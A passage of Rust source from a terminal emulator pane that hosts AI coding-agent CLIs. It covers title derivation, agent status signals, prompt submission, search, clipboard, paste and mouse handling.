            Some((prefix, rest)) if prefix.contains('@') && !prefix.contains(' ') && !rest.is_empty() => rest.trim(),
            _ => title,
        };
        // Agent CLIs put their own mark in front of the window title ("✳ Claude Code"). Next to
        // the logo it reads as two icons, so the mark goes.
        let title = strip_agent_mark(title);
        let title = program_of_command_line(title).unwrap_or(title);
        // A Windows console program that sets no title of its own shows its image path
        // (`C:\Program Files\…\pwsh.exe`): a shell is named by its folder, anything else by its name.
        if let Some(program) = console_image_title(title) {
            if !matches!(program.as_str(), "pwsh" | "powershell" | "cmd" | "bash" | "wsl") {
                return program;
            }
            let dir = self.display_cwd();
            return dir.file_name().map(|n| n.to_string_lossy().into_owned()).unwrap_or_else(|| dir.display().to_string());
        }
        if title.is_empty() {
            self.spec.title.clone()
        } else if title == "~" {
            // A lone "~" (shell title in the home folder) says little; show where that is.
            crate::launch::home_dir().display().to_string()
        } else {
            title.to_string()
        }
    }

    /// Directory the shell is in right now (follows `cd`), falling back to the launch directory.
    pub fn current_dir(&self) -> PathBuf {
        self.backend
            .as_ref()
            .and_then(|b| crate::procinfo::cwd_of(b.child_pid))
            .or_else(|| self.live_cwd.clone())
            .filter(|p| p.is_dir())
            .unwrap_or_else(|| self.spec.cwd.clone())
    }

    /// Debug driver: which session this pane follows and why (`panes`).
    pub fn debug_session(&self) -> String {
        format!(
            "pane {} kind={:?} tool={} live={:?} launched={:?} hooked={:?} model={:?} context={:?}",
            self.pane_id,
            self.agent_kind(),
            self.tool_id(),
            self.session_id_live,
            self.spec.session_id,
            self.hook_session,
            self.stats.as_ref().and_then(|s| s.model.clone()),
            self.stats.as_ref().and_then(|s| s.context_percent()).map(|p| p.round()),
        )
    }

    /// Visible text with non-ASCII characters shown as code points (debug builds only).
    pub fn debug_screen_text(&self) -> String {
        let Some(backend) = &self.backend else { return String::new() };
        let term = backend.term.lock();
        let mut out = String::new();
        for cell in term.renderable_content().display_iter {
            let c = cell.c;
            if cell.point.column.0 == 0 {
                out.push('\n');
            }
            if c.is_ascii() {
                out.push(c)
            } else {
                out.push_str(&format!("<U+{:04X}>", c as u32))
            }
        }
        out.lines().filter(|l| !l.trim().is_empty()).collect::<Vec<_>>().join("\n")
    }

    /// Usage meter value: the transcript's rate limits (Codex) or the live statusline report (Claude).
    pub fn usage_percent(&self) -> Option<f64> {
        self.stats.as_ref().and_then(|s| s.rate_limit_percent).or(self.live_usage)
    }

    /// `stats` with the window Claude Code reported, when it did.
    fn with_live_window(&self, mut stats: Option<agentty_bridge::SessionStats>) -> Option<agentty_bridge::SessionStats> {
        if let (Some(stats), Some(window)) = (stats.as_mut(), self.live_window) {
            stats.context_window = window;
        }
        stats
    }

    pub fn apply_signal(&mut self, signal: crate::agent_signal::AgentSignal, cx: &mut Context<Self>) {
        let crate::agent_signal::AgentSignal { kind, message, detail, .. } = signal;
        if kind == SignalKind::ContextWindow {
            let window = message.and_then(|m| m.parse().ok());
            if window.is_some() && window != self.live_window {
                self.live_window = window;
                let stats = self.stats.take();
                self.stats = self.with_live_window(stats);
                cx.emit(TerminalEvent::StatusChanged);
                cx.notify();
            }
            return;
        }
        if kind == SignalKind::Usage {
            let usage = message.and_then(|m| m.parse().ok());
            if usage != self.live_usage {
                self.live_usage = usage;
                cx.emit(TerminalEvent::StatusChanged);
                cx.notify();
            }
            return;
        }
        // Codex finishing the side conversation that names its session: the turn goes on, and that
        // conversation (it has no transcript) is not the session this pane follows.
        if kind == SignalKind::Stop && crate::agent_signal::is_codex_titling(message.as_deref()) {
            return;
        }
        self.last_activity_ms = crate::ui::now_ms();
        // Where the session works now; the next probe (within a second) shows it, with its branch.
        if detail.cwd.is_some() && detail.cwd.as_deref() != self.agent_cwd.as_deref() {
            self.agent_cwd = detail.cwd.as_deref().map(Path::to_path_buf);
        }
        if let Some(session) = detail.session.clone() {
            if self.hook_session.as_ref() != Some(&session) {
                // The agent said which session it is: the next probe reads that transcript. The
                // one before stays at hand: Codex also reports the side conversation that names
                // the session, which has no transcript of its own.
                self.hook_previous = self.hook_session.replace(session);
                self.model_probe = None;
            }
        }
        let mut notice = None;
        match kind {
            // A question to the user: the agent waits for the answer, which is told like a
            // permission request (a notice, the system notification, the banner until answered).
            SignalKind::Working if detail.asks_user() => {
                let question = detail.target.clone();
                let new = self.wait_on_user(AgentStatus::Question(question.clone()));
                return self.finish_signal(new.then_some(NoticeKind::Question), question, cx);
            }
            SignalKind::Working => {
                // The main agent moved on (a prompt, a tool that ran — the user answered): the
                // next request is a new one. A subagent's tool call says nothing about that.
                if detail.subagent.is_none() {
                    self.ask_gate.resume();
                    // The hook also reports what the CLI itself sends the agent, such as a background
                    // task's notification: that must not take the place of what the person asked.
                    if let Some(prompt) = detail.prompt.as_deref().and_then(crate::workbench::prompt_words) {
                        self.last_prompt = Some(prompt);
                    }
                }
                if let Some((id, _)) = &detail.subagent {
                    // Tool calls inside a subagent keep the main turn working.
                    if let (Some(run), Some(tool)) = (self.subagents.iter_mut().find(|r| &r.id == id), detail.tool.clone()) {
                        run.last_tool = Some((tool, detail.target.clone()));
                        run.last_active = Instant::now();
                    }
                } else if let Some(tool) = detail.tool.clone() {
                    if let Some(event) = detail.plan.as_deref().cloned() {
                        crate::session_plan::apply(&mut self.plan, event);
                    }
                    if let Some(event) = detail.schedule.as_deref().cloned() {
                        crate::agent_schedule::apply(&mut self.schedules, event, chrono::Utc::now().timestamp_millis());
                    }
                    if matches!(tool.as_str(), "Agent" | "Task") {
                        // Subagents start in call order; SubagentStart does not repeat the task.
                        self.pending_subagent_tasks.push_back(detail.target.clone());
                        if self.pending_subagent_tasks.len() > 8 {
                            self.pending_subagent_tasks.pop_front();
                        }
                    }
                    self.last_tool = Some((tool, detail.target.clone()));
                }
                self.status = AgentStatus::Working;
                self.working_since.get_or_insert_with(Instant::now);
                self.quiet_ticks = 0;
            }
            SignalKind::Stop => {
                self.ask_gate.resume();
                self.stopped_at = Some(Instant::now());
                self.status = AgentStatus::Finished(message.clone());
                self.attention = true;
                // Codex says what it answered; Claude Code's Stop hook does not, so the notice waits
                // a moment for the first line of the reply from the transcript.
                if message.is_none() && self.announce_with_headline(cx) {
                    notice = None;
                } else {
                    notice = Some(NoticeKind::Finished);
                }
            }
            SignalKind::Permission => {
                let label = detail.tool.as_deref().map(|tool| tool_label(tool, detail.target.as_deref()));
                let new = self.wait_on_user(AgentStatus::Permission(label.clone()));
                if new {
                    self.ask_request = detail.tool.clone().map(|tool| (tool, detail.request.clone()));
                }
                return self.finish_signal(new.then_some(NoticeKind::Permission), label, cx);
            }
            SignalKind::Notification => match detail.notification_type.as_deref() {
                // Sent a while after a finished turn; the finish was already reported.
                Some("idle_prompt") | Some("auth_success") | Some("agent_completed") => return,
                Some("permission_prompt") | Some("worker_permission_prompt") => {
                    if self.status.needs_user() {
                        return;
                    }
                    let label = self.last_tool.as_ref().map(|(t, target)| tool_label(t, target.as_deref())).or(message.clone());
                    let new = self.wait_on_user(AgentStatus::Permission(label.clone()));
                    return self.finish_signal(new.then_some(NoticeKind::Permission), label, cx);
                }
                Some(_) => {
                    let new = self.wait_on_user(AgentStatus::Question(message.clone()));
                    notice = new.then_some(NoticeKind::Question);
                }
                // Older versions don't say why; the message does.
                None => {
                    let waiting_idle = message.as_deref().is_some_and(|m| m.contains("waiting for your input"));
                    if waiting_idle && !matches!(self.status, AgentStatus::Working) {
                        return;
                    }
                    let permission = message.as_deref().is_some_and(|m| m.contains("permission"));
                    let status = if permission { AgentStatus::Permission(message.clone()) } else { AgentStatus::Question(message.clone()) };
                    let new = self.wait_on_user(status);
                    notice = new.then_some(if permission { NoticeKind::Permission } else { NoticeKind::Question });
                }
            },
            SignalKind::Notify => {
                self.attention = true;
                notice = Some(NoticeKind::Message);
            }
            SignalKind::SubagentStart => {
                // Claude Code's own background helpers report no agent type; they are not the user's subagents.
                if let Some((id, agent_type)) = detail.subagent.filter(|(_, kind)| !kind.is_empty()) {
                    let task = self.pending_subagent_tasks.pop_front().flatten();
                    self.subagents.retain(|r| r.id != id);
                    self.subagents.push(SubagentRun {
                        id,
                        kind: agent_type,
                        task,
                        started: Instant::now(),
                        finished: None,
                        last_tool: None,
                        result: None,
                        last_active: Instant::now(),
                    });
                    // Keep the list bounded for long sessions.
                    if self.subagents.len() > 40 {
                        self.subagents.remove(0);
                    }
                }
                self.status = AgentStatus::Working;
                self.working_since.get_or_insert_with(Instant::now);
            }
            SignalKind::SubagentStop => {
                // Its list entry goes; the id stays marked until the agent's state is cleared, so
                // the row reads "stopping" until its transcript says it finished.
                if let Some((id, _)) = &detail.subagent {
                    if self.stopping_subagents.contains(id) {
                        crate::subagent_stop::forget(self.pane_id, id);
                    }
                }
                if let Some((id, agent_type)) = detail.subagent.filter(|(_, kind)| !kind.is_empty()) {
                    match self.subagents.iter_mut().find(|r| r.id == id) {
                        Some(run) => {
                            run.finished = Some(Instant::now());
                            run.result = message.clone();
                        }
                        None => {
                            let now = Instant::now();
                            self.subagents.push(SubagentRun {
                                id,
                                kind: agent_type,
                                task: None,
                                started: now,
                                finished: Some(now),
                                last_tool: None,
                                result: message.clone(),
                                last_active: now,
                            })
                        }
                    }
                }
            }
            SignalKind::SessionEnd => {
                // The CLI is exiting: show the shell state right away instead of on the next probe.
                if self.spec.kind != PaneKind::Shell {
                    self.agent_exited = true;
                }
                self.live_agent = None;
                self.live_tool = None;
                self.live_tool_pid = None;
                self.forget_agent_state();
            }
            SignalKind::Usage | SignalKind::ContextWindow => {}
        }
        if self.status != AgentStatus::Working {
            self.working_since = None;
        }
        self.finish_signal(notice, message, cx);
    }

    /// Announces a finished Claude Code turn with the first line of what it answered instead of a
    /// bare "Done". `false` when there is no transcript to read: the caller announces right away.
    fn announce_with_headline(&mut self, cx: &mut Context<Self>) -> bool {
        if self.agent_kind() != Some(PaneKind::Claude) {
            return false;
        }
        let Some(session) = self.session_id_live.clone().or_else(|| self.spec.session_id.clone()) else { return false };
        cx.spawn(async move |this, cx| {
            // The hook fires as the turn ends; give the last line of the transcript time to land.
            cx.background_executor().timer(Duration::from_millis(150)).await;
            let headline = cx
                .background_spawn(async move {
                    agentty_bridge::claude::find(&session).ok().and_then(|path| agentty_bridge::claude::last_reply_headline(&path))
                })
                .await;
            let _ = this.update(cx, |view, cx| {
                if matches!(view.status, AgentStatus::Finished(None)) {
                    view.status = AgentStatus::Finished(headline.clone());
                }
                cx.emit(TerminalEvent::Notified { kind: NoticeKind::Finished, message: headline });
                cx.notify();
            });
        })
        .detach();
        true
    }

    fn finish_signal(&mut self, notice: Option<NoticeKind>, message: Option<String>, cx: &mut Context<Self>) {
        if self.status != AgentStatus::Working {
            self.working_since = None;
        }
        if let Some(kind) = notice {
            cx.emit(TerminalEvent::Notified { kind, message });
        }
        cx.emit(TerminalEvent::StatusChanged);
        cx.notify();
    }

    /// Marks the pane as seen (like reading a notification).
    pub fn acknowledge(&mut self, cx: &mut Context<Self>) {
        if self.attention {
            self.attention = false;
            cx.emit(TerminalEvent::StatusChanged);
            cx.notify();
        }
    }

    /// Types text into the program as a paste, without submitting.
    /// Case-insensitive plain-text search over the whole buffer; jumps to the newest match.
    pub fn set_search(&mut self, query: &str, cx: &mut Context<Self>) {
        const MAX_MATCHES: usize = 5_000;
        if query.is_empty() {
            self.search = None;
            return cx.notify();
        }
        let Some(backend) = &self.backend else { return };
        let escaped: String = query.chars().flat_map(|c| if "\\.+*?()|[]{}^$#&-~".contains(c) { vec!['\\', c] } else { vec![c] }).collect();
        let Ok(mut regex) = RegexSearch::new(&format!("(?i){escaped}")) else { return };
        let matches: Vec<Match> = {
            let term = backend.term.lock();
            let grid = term.grid();
            let start = GridPoint::new(grid.topmost_line(), Column(0));
            let end = GridPoint::new(grid.bottommost_line(), grid.last_column());
            RegexIter::new(start, end, Direction::Right, &term, &mut regex).take(MAX_MATCHES).collect()
        };
        let current = matches.len().saturating_sub(1);
        self.search = Some((std::rc::Rc::new(matches), current));
        self.reveal_search_match();
        cx.notify();
    }

    /// Moves to the next (`forward`) or previous match.
    pub fn step_search(&mut self, forward: bool, cx: &mut Context<Self>) {
        if let Some((matches, current)) = self.search.as_mut().filter(|(m, _)| !m.is_empty()) {
            let len = matches.len();
            *current = if forward { (*current + 1) % len } else { (*current + len - 1) % len };
        }
        self.reveal_search_match();
        cx.notify();
    }

    /// (current index, count) for the find bar.
    /// Process id of the pane's shell (root of its process tree).
    pub fn shell_pid(&self) -> Option<u32> {
        self.backend.as_ref().map(|b| b.child_pid)
    }

    pub fn search_position(&self) -> Option<(usize, usize)> {
        self.search.as_ref().map(|(m, c)| (if m.is_empty() { 0 } else { c + 1 }, m.len()))
    }

    fn reveal_search_match(&mut self) {
        let (Some((matches, current)), Some(backend)) = (&self.search, &self.backend) else { return };
        if let Some(found) = matches.get(*current) {
            backend.term.lock().scroll_to_point(*found.start());
        }
    }

    /// Pastes dropped files as shell-quoted paths.
    pub fn drop_paths(&mut self, paths: &[std::path::PathBuf]) {
        let text = paths.iter().map(|p| crate::launch::shell_quote(&p.display().to_string())).collect::<Vec<_>>().join(" ");
        if !text.is_empty() {
            self.insert_text(&format!("{text} "));
        }
    }

    /// Whether the program takes typed input yet, and a fingerprint of its screen: an agent's or a
    /// shell's prompt turns bracketed paste on, and the screen stops changing once it is drawn.
    pub fn input_state(&self) -> (bool, u64) {
        use std::hash::{Hash, Hasher};
        let mut hasher = std::collections::hash_map::DefaultHasher::new();
        self.screen_lines(200).hash(&mut hasher);
        (self.mode().contains(TermMode::BRACKETED_PASTE), hasher.finish())
    }

    pub fn insert_text(&mut self, text: &str) {
        let bytes = paste_payload(text, self.mode().contains(TermMode::BRACKETED_PASTE));
        self.write_user_input(bytes);
    }

    /// Submits text to the program as if pasted and entered by the user. One at a time: a prompt
    /// submitted while the previous one still waits for its Enter queues behind it, since a second
    /// paste inside that window would merge into the same input.
    pub fn submit_prompt(&mut self, text: String, cx: &mut Context<Self>) {
        if self.submit_busy {
            self.submit_queue.push_back(text);
            return;
        }
        self.submit_busy = true;
        if !waits_for_paste_mode(self.agent_kind(), self.mode().contains(TermMode::BRACKETED_PASTE)) {
            return self.paste_and_enter(text, cx);
        }
        cx.spawn(async move |this, cx| {
            let started = Instant::now();
            while started.elapsed() < SUBMIT_READY_WAIT {
                let waiting =
                    this.update(cx, |view, _| waits_for_paste_mode(view.agent_kind(), view.mode().contains(TermMode::BRACKETED_PASTE)));
                match waiting {
                    Ok(true) => cx.background_executor().timer(SUBMIT_READY_LOOK).await,
                    Ok(false) => break,
                    Err(_) => return,
                }
            }
            let _ = this.update(cx, |view, cx| view.paste_and_enter(text, cx));
        })
        .detach();
    }

    /// The paste and its Enter, once the program can take them.
    fn paste_and_enter(&mut self, text: String, cx: &mut Context<Self>) {
        let sent = text.clone();
        let bracketed = self.mode().contains(TermMode::BRACKETED_PASTE);
        self.write_user_input(paste_payload(&text, bracketed));
        if self.agent_kind() == Some(PaneKind::Codex) {
            self.ask_gate.resume();
            self.status = AgentStatus::Working;
            self.working_since = Some(Instant::now());
            cx.emit(TerminalEvent::StatusChanged);
        }
        // Give the TUI a moment to process the paste before pressing Enter.
        cx.spawn(async move |this, cx| {
            cx.background_executor().timer(Duration::from_millis(200)).await;
            // A message from another session can be held meanwhile: this Enter would answer that
            // prompt. The text stays in the input until the user has.
            loop {
                let held = this.update(cx, |view, _| held_message_choice(&view.screen_lines(40)).is_some());
                match held {
                    Ok(true) => cx.background_executor().timer(Duration::from_millis(300)).await,
                    Ok(false) => break,
                    Err(_) => return,
                }
            }
            let _ = this.update(cx, |view, _| view.write(b"\r".to_vec()));
            // A busy program can miss that Enter, and the text then just sits in the input with
            // nobody knowing. Pressed again only while exactly what was sent is still there.
            for wait in SUBMIT_RECHECKS_MS {
                cx.background_executor().timer(Duration::from_millis(wait)).await;
                let pressed = this.update(cx, |view, _| {
                    let lines = view.screen_lines(40);
                    let left = sent_text_in_input(&lines, &sent);
                    if left && held_message_choice(&lines).is_none() {
                        view.write(b"\r".to_vec());
                    }
                    left
                });
                match pressed {
                    Ok(true) => {}
                    Ok(false) => break,
                    Err(_) => return,
                }
            }
            let _ = this.update(cx, |view, cx| {
                view.submit_busy = false;
                if let Some(next) = view.submit_queue.pop_front() {
                    view.submit_prompt(next, cx);
                }
            });
        })
        .detach();
    }

    fn handle_events(&mut self, events: Vec<TermEvent>, cx: &mut Context<Self>) {
        for event in events {
            match event {
                TermEvent::Wakeup | TermEvent::MouseCursorDirty | TermEvent::CursorBlinkingChange => {}
                TermEvent::Title(title) => {
                    self.title = title;
                    cx.emit(TerminalEvent::TitleChanged);
                }
                TermEvent::ResetTitle => {
                    self.title = self.spec.title.clone();
                    cx.emit(TerminalEvent::TitleChanged);
                }
                TermEvent::PtyWrite(text) => self.write(text.into_bytes()),
                TermEvent::ClipboardStore(_, text) => {
                    // A copy right after the button was let go is the program's own selection
                    // (Claude Code copies what is dragged over).
                    if let Some((at, _)) = self.last_mouse_up.filter(|(_, when)| when.elapsed() < Duration::from_millis(1500)) {
                        cx.emit(TerminalEvent::Selected { text: text.clone(), at });
                    }
                    cx.write_to_clipboard(ClipboardItem::new_string(text))
                }
                // Programs may not read the clipboard via OSC 52: any output (a `cat`-ed file, a remote
                // host) could otherwise exfiltrate it. Writes are still allowed.
                TermEvent::ClipboardLoad(..) => {}
                TermEvent::ColorRequest(index, format) => {
                    let theme = terminal_theme(cx).clone();
                    let rgb = self
                        .backend
                        .as_ref()
                        .map(|b| b.term.lock().colors()[index].unwrap_or_else(|| to_rgb(default_color(&theme, index))));
                    if let Some(rgb) = rgb {
                        self.write(format(rgb).into_bytes());
                    }
                }
                TermEvent::TextAreaSizeRequest(format) => {
                    if let Some(size) = self.backend.as_ref().map(|b| b.size()) {
                        let window_size = alacritty_terminal::event::WindowSize {
                            num_lines: size.lines as u16,
                            num_cols: size.columns as u16,
                            cell_width: size.cell_width,
                            cell_height: size.cell_height,
                        };
                        self.write(format(window_size).into_bytes());
                    }
                }
                TermEvent::Bell => {
                    if !self.focused {
                        self.attention = true;
                        cx.emit(TerminalEvent::StatusChanged);
                        cx.emit(TerminalEvent::Notified { kind: NoticeKind::Bell, message: None });
                    }
                }
                TermEvent::ChildExit(_) | TermEvent::Exit => {
                    self.backend = None;
                    cx.emit(TerminalEvent::Exited);
                }
            }
        }
        self.request_repaint(cx);
    }

    /// Repaints at most once per [`REPAINT_INTERVAL`], always painting the last output: a burst of
    /// program output becomes one frame instead of one frame per write.
    fn request_repaint(&mut self, cx: &mut Context<Self>) {
        let since = self.last_repaint.elapsed();
        if since >= REPAINT_INTERVAL {
            self.last_repaint = Instant::now();
            self.repaint_pending = None;
            return cx.notify();
        }
        if self.repaint_pending.is_some() {
            return;
        }
        let wait = REPAINT_INTERVAL - since;
        self.repaint_pending = Some(cx.spawn(async move |this, cx| {
            cx.background_executor().timer(wait).await;
            let _ = this.update(cx, |view, cx| {
                view.repaint_pending = None;
                view.last_repaint = Instant::now();
                cx.notify();
            });
        }));
    }

    pub fn write(&mut self, bytes: Vec<u8>) {
        match &self.backend {
            Some(backend) => backend.write(bytes),
            None if !self.spawned => self.pending_input.push(bytes),
            None => {}
        }
    }

    /// How long output waits after a repaint before the next one: none right after the user typed
    /// here (echo stays immediate), 30 repaints a second otherwise, 10 while the window is not the
    /// active one.
    /// The wait ends on the next tick of a clock all panes share, so several busy panes repaint
    /// in the same frame instead of one after another.
    fn output_gap(&self) -> Duration {
        let now = crate::ui::now_ms();
        let gap = if !self.window_active {
            OUTPUT_GAP_INACTIVE
        } else if now.saturating_sub(self.last_activity_ms) < TYPING_ECHO_MS {
            return Duration::ZERO;
        } else {
            OUTPUT_GAP
        };
        let gap = gap.as_millis() as u64;
        Duration::from_millis(gap - now % gap)
    }

    /// Input typed by the user: snaps the viewport back to the prompt and drops any selection.
    fn write_user_input(&mut self, bytes: Vec<u8>) {
        self.last_activity_ms = crate::ui::now_ms();
        if let Some(backend) = &self.backend {
            let mut term = backend.term.lock();
            term.scroll_display(Scroll::Bottom);
            term.selection = None;
        }
        self.kept_selection = None;
        self.cursor_visible = true;
        self.write(bytes);
    }

    pub fn mode(&self) -> TermMode {
        self.backend.as_ref().map(|b| *b.term.lock().mode()).unwrap_or_else(TermMode::empty)
    }

    fn activate(&mut self, cx: &mut Context<Self>) {
        self.acknowledge(cx);
        cx.emit(TerminalEvent::Activated);
    }

    fn on_key_down(&mut self, event: &KeyDownEvent, window: &mut Window, cx: &mut Context<Self>) {
        self.activate(cx);
        let keystroke = &event.keystroke;
        // Windows Terminal's convention: Ctrl+V pastes, and Ctrl+C copies while text is selected
        // (clearing the selection); without one it stays the interrupt.
        let m = keystroke.modifiers;
        if cfg!(windows) && m.control && !m.alt && !m.shift && !m.platform {
            if keystroke.key == "v" {
                self.paste(&Paste, window, cx);
                cx.stop_propagation();
                return;
            }
            if keystroke.key == "c" && self.copy_and_deselect(cx) {
                cx.stop_propagation();
                return;
            }
        }
        self.note_key(keystroke, cx);
        // Windows reports AltGr as Ctrl+Alt on Swiss German: the character is typed, so it goes on
        // to the text input (`replace_text_in_range`) rather than being read as a Ctrl+Alt chord.
        #[cfg(windows)]
        if keys::is_altgr_text(keystroke) {
            return;
        }
        // Option is Meta only where it types nothing the keyboard layout's user needs: `[` from ⌥8
        // on Portuguese, `@` from ⌥L on German, `ą` from ⌥A on Polish Pro go in as text.
        let option_as_meta =
            settings(cx).option_as_meta && !(cfg!(target_os = "macos") && crate::keyboard_layout::option_types_text(keystroke));
        if let Some(bytes) = keys::to_escape(keystroke, self.mode(), option_as_meta, self.live_agent.is_some()) {
            // This key went to the program rather than to the input method, so whatever was being
            // composed is not what the program has. Drawing it on would put it over the text the
            // program echoes back.
            self.marked_text = None;
            self.write_user_input(bytes);
            cx.stop_propagation();
            cx.notify();
        }
    }

    // The Edit menu's ⌘C / ⌘V / ⌘A reach this terminal even while the in-app browser's page has
    // the keyboard (a menu key equivalent never gets to a native view), so the page gets them first.
    fn copy(&mut self, _: &Copy, _: &mut Window, cx: &mut Context<Self>) {
        if crate::webview::perform_in_page(crate::webview::EditCommand::Copy) {
            return;
        }
        self.copy_selection(cx);
    }

    fn copy_selection(&mut self, cx: &mut Context<Self>) {
        self.restore_selection();
        let text = self.backend.as_ref().and_then(|b| b.term.lock().selection_to_string());
        if let Some(text) = text.filter(|t| !t.is_empty()) {
            cx.write_to_clipboard(ClipboardItem::new_string(text));
        }
    }

    /// The Edit menu's Cut: a page cuts; a terminal's text cannot be taken out, so it is copied.
    fn cut(&mut self, _: &Cut, window: &mut Window, cx: &mut Context<Self>) {
        if crate::webview::perform_in_page(crate::webview::EditCommand::Cut) {
            return;
        }
        self.copy(&Copy, window, cx);
    }

    /// Copies the selected text and clears the selection; false when nothing is selected.
    fn copy_and_deselect(&mut self, cx: &mut Context<Self>) -> bool {
        self.restore_selection();
        let Some(backend) = &self.backend else { return false };
        let mut term = backend.term.lock();
        let Some(text) = term.selection_to_string().filter(|t| !t.is_empty()) else { return false };
        term.selection = None;
        drop(term);
        self.kept_selection = None;
        cx.write_to_clipboard(ClipboardItem::new_string(text));
        cx.notify();
        true
    }

    fn paste(&mut self, _: &Paste, _: &mut Window, cx: &mut Context<Self>) {
        if crate::webview::perform_in_page(crate::webview::EditCommand::Paste) {
            return;
        }
        // Copied files, and copied images (written out as a file): paste the paths, the way a drop
        // does — an agent can read a path, not clipboard image data.
        let paths = crate::platform::drops::pasted_paths(cx);
        if !paths.is_empty() {
            self.drop_paths(&paths);
            return cx.notify();
        }
        let Some(text) = cx.read_from_clipboard().and_then(|c| c.text()) else { return };
        self.paste_text(&text);
    }

    fn paste_text(&mut self, text: &str) {
        let bytes = if self.mode().contains(TermMode::BRACKETED_PASTE) {
            format!("\x1b[200~{}\x1b[201~", text.replace('\x1b', "")).into_bytes()
        } else {
            text.replace("\r\n", "\r").replace('\n', "\r").into_bytes()
        };
        self.write_user_input(bytes);
    }

    fn clear(&mut self, _: &Clear, _: &mut Window, cx: &mut Context<Self>) {
        self.write_user_input(vec![0x0c]);
        cx.notify();
    }

    fn select_all(&mut self, _: &SelectAll, _: &mut Window, cx: &mut Context<Self>) {
        if crate::webview::perform_in_page(crate::webview::EditCommand::SelectAll) {
            return;
        }
        if let Some(backend) = &self.backend {
            let mut term = backend.term.lock();
            let top = term.grid().topmost_line();
            let bottom = term.grid().bottommost_line();
            let last_col = term.grid().last_column();
            let mut selection = Selection::new(SelectionType::Simple, GridPoint::new(top, Column(0)), Side::Left);
            selection.update(GridPoint::new(bottom, last_col), Side::Right);
            term.selection = Some(selection);
        }
        self.remember_selection();
        cx.notify();
    }

    /// Notes the selection the user just made (or changed), with its text.
    fn remember_selection(&mut self) {
        self.kept_selection = self.backend.as_ref().and_then(|backend| {
            let term = backend.term.lock();
            let selection = term.selection.clone()?;
            Some((selection, term.selection_to_string().unwrap_or_default()))
        });
    }

    /// Puts back the user's selection if the terminal dropped it while its text stayed the same,
    /// and follows it where the terminal moved it (output scrolling it up).
    fn restore_selection(&mut self) {
        if let Some(backend) = &self.backend {
            restore_selection(&mut backend.term.lock(), &mut self.kept_selection);
        }
    }

    fn grid_point(&self, position: Point<Pixels>) -> Option<(GridPoint, Side)> {
        let layout = self.layout?;
        let size = self.backend.as_ref()?.size();
        let x = ((position.x - layout.origin.x) / layout.cell_width).max(0.);
        let y = ((position.y - layout.origin.y) / layout.line_height).max(0.);
        let column = (x as usize).min(size.columns.saturating_sub(1));
        let row = (y as usize).min(size.lines.saturating_sub(1));
        let side = if x.fract() < 0.5 { Side::Left } else { Side::Right };
        let line = Line(row as i32 - layout.display_offset as i32);
        Some((GridPoint::new(line, Column(column)), side))
    }

    /// Viewport cell (0-based column, row) under `position`, for mouse reporting.
    fn viewport_cell(&self, position: Point<Pixels>) -> Option<(usize, usize)> {
        let layout = self.layout?;
        let size = self.backend.as_ref()?.size();
        let x = ((position.x - layout.origin.x) / layout.cell_width).max(0.) as usize;
        let y = ((position.y - layout.origin.y) / layout.line_height).max(0.) as usize;
        Some((x.min(size.columns.saturating_sub(1)), y.min(size.lines.saturating_sub(1))))
    }

    /// Sends an xterm mouse event (SGR when the program asked for it, legacy X10 encoding otherwise).
    fn report_mouse(&mut self, button: u8, cell: (usize, usize), pressed: bool) {
        let mode = self.mode();
        let bytes = mouse_report(button, cell, pressed, mode.contains(TermMode::SGR_MOUSE));
        if let Some(bytes) = bytes {
            self.write(bytes);
        }
    }

    /// Programs like Claude Code's full-screen UI, vim or htop take the mouse; Shift bypasses it
    /// so text can still be selected.
    fn mouse_captured(&self, shift: bool) -> bool {
        !shift && self.mode().intersects(TermMode::MOUSE_MODE)
    }

    /// The link under a grid point: an OSC 8 hyperlink, a URL or an existing file path in the line.
    fn link_at(&self, point: GridPoint) -> Option<LinkTarget> {
        let backend = self.backend.as_ref()?;
        let text: Vec<char> = {
            let term = backend.term.lock();
            let grid = term.grid();
            if point.line < grid.topmost_line() || point.line > grid.bottommost_line() {
                return None;
            }
            let row = &grid[point.line];
            if let Some(link) = row[point.column].hyperlink() {
                // The visible text of an OSC 8 link can differ from its target, so only web links
                // are opened (no file://, custom app schemes, …).
                return is_web_link(link.uri()).then(|| LinkTarget::Url(link.uri().to_string()));
            }
            (0..grid.columns()).map(|c| row[Column(c)].c).collect()
        };
        if let Some(url) = url_at(&text, point.column.0) {
            return Some(LinkTarget::Url(url));
        }
        path_and_place_at(&text, point.column.0, &self.display_cwd()).map(|(path, place)| LinkTarget::Path(path, place))
    }

    fn open_target(&mut self, target: LinkTarget, cx: &mut Context<Self>) {
        match target {
            LinkTarget::Url(url) => cx.emit(TerminalEvent::OpenLink(url)),
            LinkTarget::Path(path, place) => cx.emit(TerminalEvent::RevealPath(path, place)),
        }
    }

    fn on_mouse_down(&mut self, event: &MouseDownEvent, window: &mut Window, cx: &mut Context<Self>) {
        window.focus(&self.focus_handle, cx);
        self.activate(cx);
        if crate::keymap::link_modifier(&event.modifiers) {
            if let Some(target) = self.grid_point(event.position).and_then(|(point, _)| self.link_at(point)) {
                self.open_target(target, cx);
                return;
            }
        }
        if self.mouse_captured(event.modifiers.shift) {
            if let Some(cell) = self.viewport_cell(event.position) {
                self.mouse_reporting = true;
                self.report_mouse(0, cell, true);
            }
            return;
        }
        let Some((point, side)) = self.grid_point(event.position) else { return };
        let Some(backend) = &self.backend else { return };
        let ty = match event.click_count {
            2 => SelectionType::Semantic,
            3 => SelectionType::Lines,
            _ => SelectionType::Simple,
        };
        backend.term.lock().selection = Some(Selection::new(ty, point, side));
        self.remember_selection();
        self.selecting = true;
        cx.notify();
    }

    fn on_mouse_move(&mut self, event: &MouseMoveEvent, _: &mut Window, cx: &mut Context<Self>) {
        if event.pressed_button.is_none() {
            self.update_hover(event.position, crate::keymap::link_modifier(&event.modifiers), cx);
        }
        if self.mouse_reporting && event.pressed_button == Some(MouseButton::Left) {
            let mode = self.mode();
            if mode.intersects(TermMode::MOUSE_DRAG | TermMode::MOUSE_MOTION) {
                if let Some(cell) = self.viewport_cell(event.position).filter(|c| Some(*c) != self.last_mouse_cell) {
                    self.last_mouse_cell = Some(cell);
                    self.report_mouse(32, cell, true);
                }
            }
            return;
        }
        if !self.selecting || event.pressed_button != Some(MouseButton::Left) {
            return;
        }
        let Some((point, side)) = self.grid_point(event.position) else { return };
        self.restore_selection();
        if let Some(backend) = &self.backend {
            if let Some(selection) = backend.term.lock().selection.as_mut() {
                selection.update(point, side);
            }
        }
        self.remember_selection();
        cx.notify();
    }

    /// With ⌘ held, underlines the link under the pointer and shows where a click goes (also over
    /// full-screen apps that take the mouse, like Claude Code).
    fn update_hover(&mut self, position: Point<Pixels>, command: bool, cx: &mut Context<Self>) {
